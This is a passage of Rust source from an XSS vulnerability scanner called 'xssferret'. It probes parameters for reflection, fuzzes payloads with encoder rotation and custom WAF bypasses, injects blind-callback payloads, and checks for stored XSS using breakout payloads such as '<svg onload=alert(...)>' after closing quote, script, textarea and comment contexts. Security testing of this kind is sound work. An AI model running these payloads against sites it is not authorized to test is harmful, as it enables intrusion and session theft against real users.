                match (code, src) {
                    (Some(code), _) => scripts.push((origin, code)),
                    (None, Some(src)) if fetched < 25 => {
                        if let Ok(abs) = base.join(&src) {
                            if same_origin(&abs, &base)
                                || (args.allow_cross_origin_scripts
                                    && matches!(abs.scheme(), "http" | "https")) {
                                if let Ok(js) = fetch(client, &abs, args).await {
                                    scripts.push((abs.to_string(), js.body));
                                    fetched += 1;
                                }
                            }
                        }
                    }
                    _ => {}
                }
            }
            // Follow dynamic import() / static import chunks (SPA route
            // code), two rounds, so lazily-loaded sinks are
            // taint-tracked cross-file with the rest. Same-origin by
            // default; cross-origin chunks only with
            // --allow-cross-origin-scripts.
            let mut seen_chunks: std::collections::BTreeSet<String> =
                scripts.iter().map(|(o, _)| o.clone()).collect();
            for _round in 0..2 {
                let mut want: Vec<Url> = Vec::new();
                for (origin, code) in &scripts {
                    let from = Url::parse(origin).unwrap_or_else(|_| base.clone());
                    for imp in dom::dynamic_imports(code) {
                        if let Ok(abs) = from.join(&imp) {
                            if (same_origin(&abs, &base)
                                || (args.allow_cross_origin_scripts
                                    && matches!(abs.scheme(), "http" | "https")))
                                && seen_chunks.insert(abs.to_string()) {
                                want.push(abs);
                            }
                        }
                    }
                }
                if want.is_empty() || fetched >= 40 { break; }
                for abs in want {
                    if fetched >= 40 { break; }
                    if let Ok(js) = fetch(client, &abs, args).await {
                        scripts.push((abs.to_string(), js.body));
                        fetched += 1;
                    }
                }
            }
            rep.dom_findings = dom::taint_track_multi(&scripts);
            rep.dom_findings.extend(dom::event_handler_scan(&r.body));
            rep.dom_findings.extend(dom::framework_scan(&r.body));
        }
        Err(e) => {
            rep.error = Some(format!("{e:#}"));
            return rep;
        }
    }

    let params: Vec<String> = {
        let mut seen = Vec::new();
        for (k, _) in base.query_pairs() {
            let k = k.into_owned();
            if !seen.contains(&k) {
                seen.push(k);
            }
        }
        match &args.param {
            Some(p) => vec![p.clone()],
            None => seen,
        }
    };
    if params.is_empty() {
        rep.error = Some("no query parameters to test (add ?q=test or --param)".into());
        return rep;
    }

    // Blind injection helper: stored/blind params often do NOT
    // reflect in the immediate response, so blind payloads must be
    // sent even when the reflection probe finds nothing (the old
    // reflection-gated path silently skipped exactly those).
    let blind_inject = |rep: &mut UrlReport, param: &str, ctx: &Context| {
        if args.blind_inject {
            if let Some(cb) = &args.blind {
                rep.findings.push(Finding {
                    url: raw.to_string(),
                    parameter: param.to_string(),
                    context: ctx.to_string(),
                    payload: Some(format!("blind callback -> {cb}")),
                    status: "blind_injected".into(),
                    snippet: "watch your callback listener".into(),
                    contexts: vec![ctx.to_string()],
                    confidence: 20,
                    confidence_level: confidence_level(20),
                    confidence_reasons: vec![
                        "blind payload injected; unconfirmed until a callback hit arrives".into()],
                    occurrences: 1,
                    ..Default::default()
                });
            }
        }
    };

    for param in &params {
        // 1) Reflection check (kxss-style probe, random marker so a
        // static/stored fixed marker cannot fake reflection)
        let marker = format!("xssferret{}", payloads::random_marker(10));
        let probe_resp = match send_value(
            client, &base, param, &payloads::probe_with(&marker), args).await {
            Ok(r) => r,
            Err(_) => continue,
        };
        let body = probe_resp.body.clone();
        let reflections = context::analyze(&body, &marker);
        if reflections.is_empty() {
            // Not reflected: still send blind payloads if asked.
            if args.blind_inject {
                if let Some(cb) = &args.blind {
                    let set = blind::generate(cb, param);
                    for payload in &set.payloads {
                        let _ = send_value(client, &base, param, payload, args).await;
                    }
                }
                blind_inject(&mut rep, param, &Context::Unknown);
            }
            continue;
        }
        // Use the most dangerous context seen for this parameter
        let best = reflections
            .iter()
            .min_by_key(|r| context_priority(&r.context))
            .unwrap();
        let ctx = best.context.clone();
        let surviving: String = best.surviving_chars.iter().collect();
        let snippet = best.snippet.clone();
        let mut all_contexts: Vec<Context> = Vec::new();
        for r in &reflections {
            if !all_contexts.contains(&r.context) { all_contexts.push(r.context.clone()); }
        }
        all_contexts.sort_by_key(|c| context_priority(c));

        let mut finding = Finding {
            url: raw.to_string(),
            parameter: param.clone(),
            context: ctx.to_string(),
            surviving_chars: surviving,
            payload: None,
            status: "reflection_only".into(),
            snippet: snippet.clone(),
            payload_url: None,
            verified: None,
            verify_note: None,
            contexts: all_contexts.iter().map(|c| c.to_string()).collect(),
            encoder: None,
            payload_source: None,
            char_status: BTreeMap::new(),
            likely_exploitable: false,
            occurrences: 1,
            ..Default::default()
        };
        if args.per_char {
            finding.char_status = probe_char_status(client, &base, param, args).await;
            finding.likely_exploitable = finding.char_status.iter()
                .any(|(c, st)| st == "raw" && "<>\"'`".contains(c.as_str()));
        }

        // 2) Payload fuzzing across every context; encoder rotation
        // optional. ACCURACY GATE: verbatim reflection alone is NOT
        // confirmation. A payload confirms only if (a) a new
        // occurrence (not in the baseline) lands somewhere it can
        // execute (landing re-check: attribute/script-string/inert
        // element breakout shape), (b) the response is an HTML
        // document, and (c) it is not a WAF/auth block page.
        // Verbatim-but-inert / non-HTML / blocked reflections are
        // recorded with their own status + low confidence and the
        // fuzzing CONTINUES -- a later payload may break out where
        // an earlier generic tag could not.
        let mut inert: Option<(String, String, String)> = None; // status, reason, landing
        if !args.reflect_only {
            let mut tried: Vec<String> = Vec::new();
            'outer: for c in &all_contexts {
                // Manual payloads first -- especially when a WAF is in
                // front (rep.waf_hint), the user's crafted bypass gets
                // tried before any built-in, with encoder rotation on.
                let mut ordered: Vec<(String, bool)> = args.custom_payloads.iter()
                    .map(|p| (p.clone(), true)).collect();
                ordered.extend(payloads::for_context(c).into_iter().map(|p| (p, false)));
                for (payload, is_custom) in ordered {
                    if tried.contains(&payload) { continue; }
                    tried.push(payload.clone());
                    let rotate = args.encoders || (is_custom && rep.waf_hint.is_some());
                    let encoders: &[&str] = if rotate { payloads::ENCODER_ORDER } else { &["none"] };
                    for enc in encoders {
                        let sent = payloads::encode(enc, &payload);
                        let Ok(r) = send_value(client, &base, param, &sent, args).await
                            else { continue };
                        // Which form reflected? raw payload (server
                        // decoded the encoding) or the sent form itself
                        // for none/case-toggle (case-mangled HTML still
                        // executes; case-mangled JS does not).
                        let (reflected, is_sent_form) =
                            if r.body.contains(&payload) {
                                (payload.clone(), false)
                            } else if *enc == "case_toggle" && r.body.contains(&sent) {
                                (sent.clone(), true)
                            } else {
                                if finding.reflection_encoding.is_none() {
                                    let e = context::reflection_encoding(&r.body, &payload);
                                    if e != "not_reflected" {
                                        finding.reflection_encoding = Some(e.into());
                                    }
                                }
                                continue;
                            };
                        let verdict = context::landing_verdict(
                            &r.body, &baseline_body, &reflected);
                        if verdict.occurrences == 0
                            || verdict.baseline_occurrences == verdict.occurrences {
                            continue; // static content, not our reflection
                        }
                        let landing_name = verdict.landing.as_ref()
                            .map(|l| l.name().to_string())
                            .unwrap_or_else(|| c.to_string());
                        // case-mangled JS identifiers do not execute
                        let case_js_inert = is_sent_form
                            && matches!(verdict.landing,
                                Some(context::Landing::ScriptString(_))
                                | Some(context::Landing::ScriptTemplate)
                                | Some(context::Landing::ScriptCode))
                            && !reflected.to_ascii_lowercase().contains("</script");
                        if !verdict.executable || case_js_inert {
                            if inert.is_none() {
                                inert = Some(("reflected_inert".into(),
                                    if case_js_inert {
                                        "case-mangled payload in script landing: JS identifiers are case-sensitive".into()
                                    } else { verdict.reason.clone() },
                                    landing_name));
                            }
                            continue;
                        }
                        if !r.is_html() {
                            if inert.is_none() {
                                inert = Some(("reflected_non_html".into(),
                                    format!("payload reflects executable-shaped but Content-Type is {} (not an HTML document)",
                                        r.content_type()),
                                    landing_name));
                            }
                            continue;
                        }
                        if r.is_block_status() {
                            if inert.is_none() {
                                inert = Some(("reflected_blocked".into(),
                                    format!("payload reflected on HTTP {} block/auth page, not the application response", r.code),
                                    landing_name));
                            }
                            continue;
                        }
                        // Confirmed: executable landing in an HTML doc.
                        finding.payload_url = Some(set_param(&base, param, &sent).to_string());
                        finding.payload = Some(payload.clone());
                        finding.encoder = Some(enc.to_string());
                        finding.payload_source = Some(
                            if is_custom { "custom" } else { "builtin" }.into());
                        finding.context = c.to_string();
                        finding.status = "reflected_unencoded".into();
                        finding.landing_context = Some(landing_name);
                        finding.reflection_encoding = Some("raw".into());
                        finding.likely_exploitable = true;
                        let mut score: i32 = 85;
                        let mut reasons = vec![verdict.reason.clone()];
                        if *enc != "none" {
                            score -= 10;
                            reasons.push(format!("confirmed via {enc} encoder rotation"));
                        }
                        if rep.waf_hint.is_some() {
                            score -= 5;
                            reasons.push("WAF hint present".into());
                        }
                        if r.csp_blocks_inline() {
                            score -= 20;
                            reasons.push("CSP blocks inline script/handlers (execution currently prevented)".into());
                        }
                        if r.code >= 400 {
                            score -= 5;
                            reasons.push(format!("reflected on HTTP {} response", r.code));
                        }
                        if finding.likely_exploitable && args.per_char {
                            score += 5;
                            reasons.push("per-char probe: meta-chars survive raw".into());
                        }
                        finding.set_confidence(score.clamp(5, 95) as u8, "");
                        finding.confidence_reasons = reasons;
                        break 'outer;
                    }
                }
            }
        }
        if finding.status == "reflection_only" {
            if let Some((status, reason, landing)) = inert {
                finding.status = status.clone();
                finding.landing_context = Some(landing);
                if finding.reflection_encoding.is_none() {
                    finding.reflection_encoding = Some("raw".into());
                }
                let score = match status.as_str() {
                    "reflected_non_html" => 25,
                    "reflected_blocked" => 30,
                    _ => 15,
                };
                finding.set_confidence(score, reason);
            } else {
                // Reflection only: score by surviving meta-chars.
                let score = 10 + (finding.surviving_chars.len() as u8) * 6
                    + if finding.likely_exploitable { 15 } else { 0 };
                let enc_note = finding.reflection_encoding.clone()
                    .map(|e| format!("payload reflection encoding: {e}"))
                    .unwrap_or_else(|| "marker reflected, no payload confirmed".into());
                finding.set_confidence(score.min(49), enc_note);
            }
        }
        rep.findings.push(finding);

        // 3) Blind payloads (opt-in injection)
        if args.blind_inject {
            if let Some(cb) = &args.blind {
                let set = blind::generate(cb, param);
                for payload in &set.payloads {
                    let _ = send_value(client, &base, param, payload, args).await;
                }
            }
            blind_inject(&mut rep, param, &ctx);
        }
    }
    if args.stored {
        // Batch markers: inject every param first (unique marker
        // each), then fetch each check page ONCE and match all
        // markers -- all-pages mode costs pages+params requests,
        // not pages x params.
        rep.findings.extend(stored_check_batch(client, &base, &params, args).await);
    }
    if args.scan_headers {
        for h in ["User-Agent", "Referer", "X-Forwarded-For"] {
            let marker = format!("xssferret{}", payloads::random_marker(10));
            // Probe with meta-chars: a bare alphanumeric marker
            // survives HTML-encoding too, so marker-only reflection
            // was a false-positive source.
            let value = payloads::probe_with(&marker);
            let (reflected, landing, encoding) =
                match fetch_extra(client, &base, args, &[(h.into(), value)]).await {
                    Ok(r) => {
                        let refs = context::analyze(&r.body, &marker);
                        let raw_chars = refs.iter()
                            .any(|x| x.surviving_chars.contains(&'<')
                                && x.surviving_chars.contains(&'>'));
                        let landing = refs.first()
                            .map(|x| x.context.to_string());
                        (raw_chars && r.is_html() && !r.is_block_status(),
                         landing,
                         Some(context::reflection_encoding(
                             &r.body, &format!("{marker}<>")).to_string()))
                    }
                    Err(_) => (false, None, None),
                };
            rep.header_reflections.push(HeaderReflection {
                header: h.into(), reflected_directly: reflected,
                landing_context: landing, reflection_encoding: encoding,
            });
        }
    }
    rep
}

/// One stored-XSS probe: a unique marker + payload per parameter, so
/// many parameters can be injected first and matched against each
/// check page in a single fetch (batch markers).
struct StoredProbe {
    param: String,
    marker: String,
    payload: String,
}

/// Pages to re-fetch for --stored: same URL + --stored-url pages +
/// --stored-host root/listing paths (+ auto-discovered/all pages,
/// which arrive via args.stored_urls).
fn stored_check_url_list(base: &Url, args: &ScanArgs) -> Vec<Url> {
    let mut check_urls: Vec<Url> = vec![base.clone()];
    for u in &args.stored_urls {
        if let Ok(u) = Url::parse(u) {
            if !check_urls.contains(&u) { check_urls.push(u); }
        }
    }
    // --stored-host: payload may render on a separate admin host.
    // Check its root + the usual listing/admin paths there.
    for host in &args.stored_hosts {
        if let Ok(root) = domain::normalize_target(host) {
            for path in ["/", "/admin", "/admin/users", "/dashboard",
                         "/comments", "/guestbook", "/list", "/users",
                         "/posts", "/reviews", "/messages", "/panel"] {
                if let Ok(u) = root.join(path) {
                    if !check_urls.contains(&u) { check_urls.push(u); }
                }
            }
        }
    }
    check_urls
}

/// Match every probe marker against one fetched check page.
#[allow(dead_code)]
fn stored_match_page(base: &Url, check: &Url, body: &str,
                     probes: &[StoredProbe]) -> Vec<Finding> {
    stored_match_page_resp(base, check, body, true, 200, probes)
}

/// Stored match with the same accuracy gate as reflected: the
/// stored payload must land somewhere executable in an HTML
/// document (a payload stored inside a <textarea>/comment/JSON
/// listing is inert -> stored_marker_only, low confidence).
fn stored_match_page_resp(base: &Url, check: &Url, body: &str,
                          is_html: bool, code: u16,
                          probes: &[StoredProbe]) -> Vec<Finding> {
    let mut out = Vec::new();
    for probe in probes {
        if !body.contains(&probe.marker) {
            continue;
        }
        let verdict = context::landing_verdict(body, "", &probe.payload);
        let (status, score, reason) = if verdict.executable && is_html
            && !matches!(code, 401 | 403 | 406 | 429 | 503) {
            ("stored_unencoded", 90u8, verdict.reason.clone())
        } else if body.contains(&probe.payload) && !is_html {
            ("stored_marker_only", 25,
             "stored payload renders in a non-HTML response".into())
        } else if body.contains(&probe.payload) {
            ("stored_marker_only", 20, verdict.reason.clone())
        } else {
            ("stored_marker_only", 20,
             "marker stored but payload encoded/stripped on render".into())
        };
        let contexts: Vec<String> = context::analyze(body, &probe.marker)
            .iter().map(|x| x.context.to_string()).collect();
        let mut f = Finding {
            url: base.to_string(),
            parameter: probe.param.clone(),
            context: contexts.first().cloned().unwrap_or_else(|| "html".into()),
            payload: Some(probe.payload.clone()),
            status: status.into(),
            snippet: snippet_around(body, &probe.marker),
            payload_url: Some(check.to_string()),
            contexts,
            likely_exploitable: status == "stored_unencoded",
            landing_context: verdict.landing.as_ref().map(|l| l.name().to_string()),
            reflection_encoding: Some(
                context::reflection_encoding(body, &probe.payload).into()),
            occurrences: 1,
            ..Default::default()
        };
        f.set_confidence(score, reason);
        out.push(f);
    }
    out
}

/// Stored-XSS second-order check, batched: inject a unique
/// marker+payload per parameter (alert argument = the verification
/// marker, so --verify can confirm execution on the listing page),
/// wait once, then fetch each check page ONCE (bounded concurrency)
/// and match all markers. Cost is params + pages requests, not
/// params x pages -- this is what makes --stored-all-pages cheap.
/// Payload verbatim = stored_unencoded; marker only (payload
/// encoded/stripped) = stored_marker_only.
async fn stored_check_batch(
    client: &reqwest::Client, base: &Url, params: &[String], args: &ScanArgs,
) -> Vec<Finding> {
    let mut probes: Vec<StoredProbe> = Vec::new();
    for param in params {
        // Multiple stored shapes: the value may render in HTML, a
        // quoted attribute, a textarea/title, or a script string on
        // the listing page -- one HTML-shaped probe misses the
        // breakout-only contexts (stored FN). Each shape carries
        // its own marker; dedupe keeps one finding per param+status.
        let shapes = [
            "{m}<svg onload=alert('{v}')>",
            "\">{m}<svg onload=alert('{v}')>",
            "' >{m}<svg onload=alert('{v}')>",
            "</textarea>{m}<svg onload=alert('{v}')>",
            "</title>{m}<svg onload=alert('{v}')>",
            "</script>{m}<svg onload=alert('{v}')>",
            "-->{m}<svg onload=alert('{v}')>",
        ];
        for shape in shapes {
            let marker = format!("xssferretstored{}", payloads::random_marker(8));
            let payload = shape.replace("{m}", &marker)
                .replace("{v}", verify::VERIFY_MARKER);
            if send_value(client, base, param, &payload, args).await.is_ok() {
                probes.push(StoredProbe { param: param.clone(), marker, payload });
            }
        }
    }
    if probes.is_empty() {
        return Vec::new();
    }
    if args.stored_wait > 0 {
        tokio::time::sleep(Duration::from_secs(args.stored_wait)).await;
    }
    let check_urls = stored_check_url_list(base, args);
    eprintln!("{} stored batch: {} param marker(s) x {} check page(s) ({} fetches, not {})",
        ui::e_tag("stored"), probes.len(), check_urls.len(),
        check_urls.len(), probes.len() * check_urls.len());
    // Fetch check pages concurrently (bounded), order preserved.
    let sem = std::sync::Arc::new(tokio::sync::Semaphore::new(
        args.threads.max(1).min(16).max(4)));
    let mut set = tokio::task::JoinSet::new();
    for (i, check) in check_urls.iter().enumerate() {
        let (client, args, sem, check) =
            (client.clone(), args.clone(), sem.clone(), check.clone());
        set.spawn(async move {
            let _permit = sem.acquire_owned().await.ok();
            let (body, is_html, code) = fetch(&client, &check, &args).await
                .map(|r| { let h = r.is_html(); (r.body, h, r.code) })
                .unwrap_or_default();
            (i, check, body, is_html, code)
        });
    }
    let mut pages: Vec<(usize, Url, String, bool, u16)> = Vec::new();
    while let Some(j) = set.join_next().await {
        if let Ok(x) = j { pages.push(x); }
    }
    pages.sort_by_key(|(i, _, _, _, _)| *i);
    let mut out = Vec::new();
    for (_, check, body, is_html, code) in &pages {
        out.extend(stored_match_page_resp(base, check, body, *is_html, *code, &probes));
    }
    out
}

/// Same origin = same scheme + host + port (a different port is a
/// different origin, e.g. a CDN/dev server on localhost:other-port).
fn same_origin(a: &Url, b: &Url) -> bool {
    let port = |u: &Url| u.port().or(match u.scheme() {
        "http" | "ws" => Some(80),
        "https" | "wss" => Some(443),
        _ => None,
    });
    a.scheme() == b.scheme()
        && a.host_str() == b.host_str()
        && port(a) == port(b)
}

fn snippet_around(body: &str, needle: &str) -> String {
    match body.find(needle) {
        Some(i) => {
            let s = (0..=i.saturating_sub(60)).rev()
                .find(|x| body.is_char_boundary(*x)).unwrap_or(0);
            let e = (i + needle.len() + 80).min(body.len());
            let e = (e..=body.len()).find(|x| body.is_char_boundary(*x)).unwrap_or(body.len());
            body[s..e].replace('\n', " ")
        }
        None => String::new(),
    }
}

fn context_priority(c: &Context) -> usize {
    match c {
        Context::Script => 0,
        Context::Html => 1,
        Context::AttributeDouble | Context::AttributeSingle => 2,
        Context::AttributeUnquoted => 3,
        Context::UrlAttribute => 4,
        Context::Textarea | Context::Title | Context::Xmp => 5,
        Context::Css => 6,
        Context::Comment => 7,
        Context::Unknown => 8,
    }
}

/// Headless-browser verification pass over reflected_unencoded findings.
/// Graceful: no Chrome / launch failure => findings stay verified=null
/// with an explanatory note, scan results are still reported.
async fn verify_findings(targets: &mut [UrlReport], args: &ScanArgs) {
    let has_candidates = targets.iter().any(|t| {
        t.findings
            .iter()
            .any(|f| (f.status == "reflected_unencoded" || f.status == "stored_unencoded")
                && f.payload.is_some())
    });
    if !has_candidates && !args.dynamic_dom {
        return;
    }
    let timeout = Duration::from_secs(args.verify_timeout);
    let verifier = match verify::Verifier::launch(args.chrome_path.as_deref(), timeout).await {
        Ok(mut v) => {
            v.set_rate_limiter(args.rate_limiter.clone());
            v.set_login(args.login_config.clone());
            v
        }
        Err(e) => {
            eprintln!("{} --verify skipped: {e}", ui::e_tag("warn"));
            for t in targets.iter_mut() {
                for f in t.findings.iter_mut() {
                    if f.status == "reflected_unencoded" || f.status == "stored_unencoded" {
                        f.verified = None;
                        f.verify_note = Some(format!("skipped: {e}"));
                    }
                }
            }
            return;
        }
    };
    eprintln!(
        "{} verifying findings in headless Chrome ({})...",
        ui::e_tag("*"), verifier.chrome_path.display()
    );
    if args.dynamic_dom {
        for t in targets.iter_mut() {
            match verifier.dynamic_dom_scan(&t.url, timeout).await {
                Ok(hits) => t.dom_dynamic_hits = hits,
                Err(e) => eprintln!("{} dynamic DOM scan skipped for {}: {e}", ui::e_tag("warn"), t.url),
            }
        }
    }
    for t in targets.iter_mut() {
        for f in t.findings.iter_mut() {
            if f.status != "reflected_unencoded" && f.status != "stored_unencoded" {
                continue;
            }
            let (Some(payload), Ok(base)) = (&f.payload, Url::parse(&f.url)) else {
                f.verify_note = Some("skipped: no payload URL".into());
                continue;
            };
            // stored: payload already carries the verify marker; load the
            // listing page where it was found. reflected: rebuild URL.
            let vurl = if f.status == "stored_unencoded" {
                match &f.payload_url {
                    Some(u) => match Url::parse(u) {
                        Ok(u) => u,
                        Err(_) => { f.verify_note = Some("skipped: bad listing URL".into()); continue; }
                    },
                    None => { f.verify_note = Some("skipped: no listing URL".into()); continue; }
                }
            } else {
                let vpayload = verify::verification_payload(payload);
                set_param(&base, &f.parameter, &vpayload)
            };
            let outcome = verifier
                .verify_url(
                    vurl.as_str(),
                    args.cookie.as_deref(),
                    &args.headers,
                    timeout,
                )
                .await;
            f.verified = outcome.verified;
            f.verify_note = Some(outcome.note);
            match outcome.verified {
                Some(true) => f.set_confidence(100,
                    "payload executed in headless Chrome"),
                Some(false) => {
                    // Reflected verbatim + executable-shaped, but did
                    // not execute: not counted as confirmed.
                    f.set_confidence(10,
                        "did not execute in headless Chrome -- downgraded, not confirmed");
                    f.likely_exploitable = false;
                }
                None => {}
            }
        }
    }
    verifier.close().await;
}

fn print_text(report: &Report, color: bool) -> String {
    // ANSI only when the report lands on a TTY stdout (never in files)
    let paint = |code: &str, text: &str| ui::paint_if(color, code, text);
    let mut s = String::new();
    s.push_str(&format!("{} {} {}\n",
        paint("1;36", "◆ xssferret"),
        paint("1;32", &format!("v{}", report.version)),
        paint("2", &format!("· theme={} · Author: {} · {}", ui::theme().name(), ui::AUTHOR, ui::GITHUB))));
    if let Some(d) = &report.domain {
        s.push_str(&format!(
            "{} Domain sweep: {} | discovered={} crawled={} rendered={} forms={} js_endpoints={} wayback={} common_paths={} params_discovered={} scan_targets={} (POST forms={})\n",
            paint("1;36", "[*]"), d.target, d.discovered_urls, d.crawled_pages, d.rendered_pages,
            d.forms_found, d.js_endpoints, d.wayback_urls,
            d.common_paths_found.len(), d.params_discovered.len(),
            d.scan_targets, d.post_form_targets));
        if let Some(f) = &d.urls_file {
            s.push_str(&format!("    urls: {} saved to {f}{}\n", d.urls_saved,
                if d.urls_only { " (--urls-only: no scanning)" } else { "" }));
        }
        for n in &d.notes { s.push_str(&format!("    {} {}\n", paint("2", "note:"), paint("2", n))); }
    }
    for t in &report.targets {
        s.push_str(&format!("\n{} {} (HTTP {})\n", paint("1;36", "[*]"), paint("1", &t.url), t.status_code.map(|c| c.to_string()).unwrap_or_else(|| "-".into())));
        if let Some(w) = &t.waf_hint {
            s.push_str(&format!("    {} WAF hint: {w} (expect filtering; try --encoders)\n", paint("1;33", if color { "[⚠ warn]" } else { "[warn]" })));
        }
        if let Some(e) = &t.error {
            s.push_str(&format!("    {} {}\n", paint("1;31", "[!]"), paint("31", e)));
        }
        if t.findings.is_empty() && t.error.is_none() {
            s.push_str(&format!("    {} no reflection found\n", paint("1;32", if color { "[✔ OK]" } else { "[OK]" })));
        }
        for f in &t.findings {
            let vuln = f.is_confirmed_status();
            let mark = if vuln { paint("1;31", if color { "[✖ VULN]" } else { "[VULN]" }) } else { paint("1;36", if color { "[ℹ info]" } else { "[info]" }) };
            s.push_str(&format!(
                "    {mark} param={} context={} surviving=[{}] status={} confidence={} ({}){}\n",
                paint("1", &f.parameter), f.context, f.surviving_chars,
                if vuln { paint("1;31", &f.status) } else { paint("36", &f.status) },
                f.confidence, f.confidence_level,
                if f.occurrences > 1 {
                    format!(" occurrences={}", f.occurrences)
                } else { String::new() }
            ));
            if let Some(l) = &f.landing_context {
                s.push_str(&format!("           landing: {l}\n"));
            }
            for r in &f.confidence_reasons {
                s.push_str(&format!("           {} {}\n", paint("2", "why:"), paint("2", r)));
            }
            if let Some(p) = &f.payload {
                s.push_str(&format!("           payload: {}\n", paint("33", p)));
            }
            if f.contexts.len() > 1 {
                s.push_str(&format!("           contexts: {}\n", f.contexts.join(", ")));
            }
            if let Some(enc) = &f.encoder {
                if enc != "none" { s.push_str(&format!("           encoder: {enc}\n")); }
            }
            if let Some(src) = &f.payload_source {
                if src == "custom" { s.push_str("           payload source: custom (--payload)\n"); }
            }
            if !f.char_status.is_empty() {
                let cs: Vec<String> = f.char_status.iter().map(|(c, st)| format!("{c}:{st}")).collect();
                s.push_str(&format!("           char survival: {}{}\n", cs.join(" "),
                    if f.likely_exploitable { paint("1;31", "  <- LIKELY EXPLOITABLE") } else { String::new() }));
            }
            match f.verified {
                Some(true) => s.push_str(&format!("           {} verified: true (executed in headless Chrome)\n", paint("1;32", if color { "[✔ OK]" } else { "[OK]" }))),
                Some(false) => s.push_str(&format!("           {} verified: false (did not execute in headless Chrome)\n", paint("1;33", if color { "[⚠ warn]" } else { "[warn]" }))),
                None => {
                    if let Some(note) = &f.verify_note {
                        s.push_str(&format!("           {} verified: skipped ({note})\n", paint("2", "[info]")));
                    }
                }
            }
            s.push_str(&format!("           {}\n", paint("2", &format!("...{}...", f.snippet))));
        }
        let sinks: Vec<_> = t.dom_hits.iter().filter(|h| h.kind == "sink").collect();
        let sources: Vec<_> = t.dom_hits.iter().filter(|h| h.kind == "source").collect();
        if !sinks.is_empty() || !sources.is_empty() {
            s.push_str(&format!(
                "    {} DOM grep: {} sink pattern(s), {} source pattern(s) — triage manually\n", paint("1;36", "[info]"),
                sinks.len(),
                sources.len()
            ));
            for h in sinks.iter().chain(sources.iter()) {
                s.push_str(&format!("      {} {} x{}\n", h.kind, h.pattern, h.count));
            }
        }
        for d in t.dom_findings.iter().filter(|d| d.confidence == "high") {
            s.push_str(&format!("    {} {}:{} {} -- {}\n", paint("1;31", if color { "[✖ DOM-HIGH]" } else { "[DOM-HIGH]" }), d.script, d.line, d.code, d.reason));
        }
        for h in &t.dom_dynamic_hits {
            s.push_str(&format!("    {} canary reached {} via {}: {}\n", paint("1;31", if color { "[✖ DOM-CONFIRMED]" } else { "[DOM-CONFIRMED]" }), h.sink, h.entry_point, h.snippet));
        }
        for h in &t.header_reflections {
            s.push_str(&format!("    header {}: reflected_directly={}\n", h.header, h.reflected_directly));
        }
        if !t.blind_payloads.is_empty() {
            s.push_str("    blind payloads generated (see JSON report / payloads command)\n");
        }
    }
    s.push_str(&format!("\n{} {}\n", paint("1;36", "◆"), paint("1;36", "Summary")));
    let rows: Vec<(String, String, &str)> = report.summary.iter().map(|(k, v)| {
        let code = match k.as_str() {
            "reflected_unencoded" | "stored_unencoded" | "dom_high" | "dom_confirmed" if *v > 0 => "1;31",
            "verified" if *v > 0 => "1;32",
            "not_verified" | "verify_skipped" if *v > 0 => "1;33",
            _ => "1",
        };
        (k.clone(), v.to_string(), code)
    }).collect();
    s.push_str(&ui::summary_table(&rows, color));
    s
}


fn esc(s: &str) -> String {
    s.replace('&', "&amp;").replace('<', "&lt;").replace('>', "&gt;").replace('"', "&quot;")
}

fn html_report(report: &Report) -> String {
    let mut b = String::new();
    b.push_str("<!DOCTYPE html><html><head><meta charset=\"utf-8\"><title>xssferret Report</title>");
    b.push_str("<style>body{font-family:system-ui,sans-serif;max-width:1100px;margin:2rem auto;padding:0 1rem;background:#0b0f14;color:#e6edf3}h1,h2{color:#58a6ff}table{border-collapse:collapse;width:100%;margin-bottom:1.2rem}th,td{border:1px solid #30363d;padding:6px 10px;font-size:13px;text-align:left;vertical-align:top}th{background:#161b22}.high{color:#ff7b72;font-weight:bold}code{background:#161b22;padding:2px 4px;border-radius:4px}.remediation{background:#141a21;border-left:3px solid #58a6ff;padding:.6rem 1rem;margin-bottom:1.5rem;font-size:13px}</style></head><body>");
    b.push_str(&format!("<h1>xssferret v{} Report</h1>", report.version));
    if let Some(d) = &report.domain {
        b.push_str(&format!("<h2>Domain sweep: {}</h2><p>discovered={} crawled={} rendered={} forms={} JS endpoints={} wayback={} common paths={} params discovered={} scan targets={} (POST forms={})</p>",
            esc(&d.target), d.discovered_urls, d.crawled_pages, d.rendered_pages,
            d.forms_found, d.js_endpoints, d.wayback_urls, d.common_paths_found.len(),
            d.params_discovered.len(), d.scan_targets, d.post_form_targets));
        if let Some(f) = &d.urls_file {
            b.push_str(&format!("<p>urls: {} saved to <code>{}</code>{}</p>", d.urls_saved, esc(f),
                if d.urls_only { " (--urls-only: no scanning)" } else { "" }));
        }
    }
    if let Some(c) = &report.crawl {
        b.push_str(&format!("<h2>Crawl</h2><p>{} pages, {} forms, {} JS-mined endpoints.</p>",
            c.pages_visited.len(), c.forms_found.len(), c.js_endpoints.len()));
        if !c.js_endpoints.is_empty() {
            b.push_str("<ul>");
            for e in &c.js_endpoints { b.push_str(&format!("<li><code>{}</code></li>", esc(e))); }
            b.push_str("</ul>");
        }
    }
    for t in &report.targets {
        b.push_str(&format!("<h2>{}</h2>", esc(&t.url)));
        if let Some(w) = &t.waf_hint { b.push_str(&format!("<p>WAF hint: <strong>{}</strong></p>", esc(w))); }
        if !t.findings.is_empty() {
            b.push_str("<table><tr><th>param</th><th>context(s)</th><th>status</th><th>payload</th><th>encoder</th><th>verified</th></tr>");
            for f in &t.findings {
                b.push_str(&format!("<tr><td>{}</td><td>{}</td><td>{}</td><td><code>{}</code></td><td>{}</td><td>{}</td></tr>",
                    esc(&f.parameter), esc(&f.contexts.join(", ")), esc(&f.status),
                    esc(f.payload.as_deref().unwrap_or("-")), esc(f.encoder.as_deref().unwrap_or("-")),
                    f.verified.map(|v| v.to_string()).unwrap_or_else(|| "-".into())));
            }
            b.push_str("</table>");
        }
        let high: Vec<_> = t.dom_findings.iter().filter(|d| d.confidence == "high").collect();
        if !high.is_empty() || !t.dom_dynamic_hits.is_empty() {
            b.push_str("<h3>DOM XSS</h3><table><tr><th>script</th><th>line</th><th>code</th><th>reason</th></tr>");
            for d in high {
                b.push_str(&format!("<tr><td>{}</td><td>{}</td><td><code>{}</code></td><td class=\"high\">{}</td></tr>",
                    esc(&d.script), d.line, esc(&d.code), esc(&d.reason)));
            }
            for h in &t.dom_dynamic_hits {
                b.push_str(&format!("<tr><td>dynamic</td><td>-</td><td><code>{}</code></td><td class=\"high\">canary reached {} via {}</td></tr>",
                    esc(&h.snippet), esc(&h.sink), esc(&h.entry_point)));
            }
            b.push_str("</table>");
        }
    }
    b.push_str("<h2>Remediation</h2>");
    for (k, v) in &report.remediation {
        b.push_str(&format!("<div class=\"remediation\"><strong>{}:</strong> {}</div>", esc(k), esc(v)));
    }
    b.push_str("</body></html>");
    b
}

